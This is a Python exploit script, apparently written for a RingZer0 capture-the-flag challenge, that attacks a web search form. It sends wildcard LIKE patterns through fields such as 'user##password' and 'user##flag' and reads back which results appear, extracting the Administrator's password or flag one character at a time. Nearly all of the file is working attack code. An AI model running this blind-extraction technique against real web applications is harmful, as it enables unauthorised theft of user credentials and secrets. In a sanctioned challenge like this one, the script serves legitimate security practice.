#!/usr/bin/env python3
import html
import re
import string
import sys
import time
import urllib.parse
import urllib.request

BASE = "http://challenges.ringzer0ctf.com:10358/"


def clean(text):
    text = re.sub(r"<script.*?</script>", " ", text, flags=re.I | re.S)
    text = re.sub(r"<style.*?</style>", " ", text, flags=re.I | re.S)
    text = re.sub(r"<[^>]+>", " ", text)
    return re.sub(r"\s+", " ", html.unescape(text)).strip()


def post(data):
    body = urllib.parse.urlencode(data).encode()
    req = urllib.request.Request(
        BASE,
        data=body,
        headers={
            "User-Agent": "codex-farmer3-blind/1.0",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    with urllib.request.urlopen(req, timeout=10) as r:
        return r.read().decode("utf-8", errors="replace")


def result_names(text):
    return [clean(x) for x in re.findall(r"<h2>(.*?)</h2>", text, re.S)]


def has_visible_result(text):
    return bool(result_names(text))


def query(field, pattern, extra=None):
    data = {"search": "search", field: pattern}
    if extra:
        data.update(extra)
    text = post(data)
    return has_visible_result(text), result_names(text), clean(text)[:500]


def extract_like(field, prefix="", extra=None, alphabet=None, max_len=80):
    alphabet = alphabet or (string.ascii_letters + string.digits + "-_{}.:@!#$%^&*()+[]=,")
    value = prefix
    print(f"\n[extract] field={field} extra={extra} start={value!r}")
    while len(value) < max_len:
        hits = []
        for ch in alphabet:
            pat = value + ch + "%"
            try:
                ok, names, _ = query(field, pat, extra)
            except Exception as e:
                print(f"  retry after {type(e).__name__} on {pat!r}: {e}", flush=True)
                time.sleep(1)
                ok, names, _ = query(field, pat, extra)
            if ok:
                hits.append((ch, names[:5]))
        print(f"  prefix={value!r} hits={hits}", flush=True)
        if len(hits) != 1:
            return value, hits
        value += hits[0][0]
        exact_ok, exact_names, _ = query(field, value, extra)
        if exact_ok:
            print(f"  exact match candidate {value!r}: {exact_names[:5]}", flush=True)
    return value, []


def main():
    tests = [
        ("user##password", "F%"),
        ("user##password", "FLAG-%"),
        ("user##password", "a%"),
        ("user##password", "A%"),
        ("user##login", "A%"),
        ("user##login", "Administrator"),
        ("user##id", "1"),
        ("user##id", "1%"),
        ("user##id", "%1%"),
    ]
    for field, pattern in tests:
        ok, names, sample = query(field, pattern)
        print(f"test {field}={pattern!r}: ok={ok} names={names[:10]} sample={sample[:220]}")

    # Try to isolate the hidden Administrator record by combining the known login
    # with blind tests on likely secret-bearing fields. If the app ANDs filters,
    # this becomes a per-admin prefix oracle; if not, the printed names expose it.
    extras = [
        {"user##login": "Administrator"},
        {"user##id": "1"},
        {"user##login": "Administrator", "user##id": "1"},
    ]
    for extra in extras:
        for field in ["user##password", "user##flag", "user_attribute##flag", "user##role"]:
            val, ambiguity = extract_like(field, prefix="", extra=extra, max_len=64)
            print(f"RESULT field={field} extra={extra} value={val!r} ambiguity={ambiguity}")


if __name__ == "__main__":
    sys.exit(main())
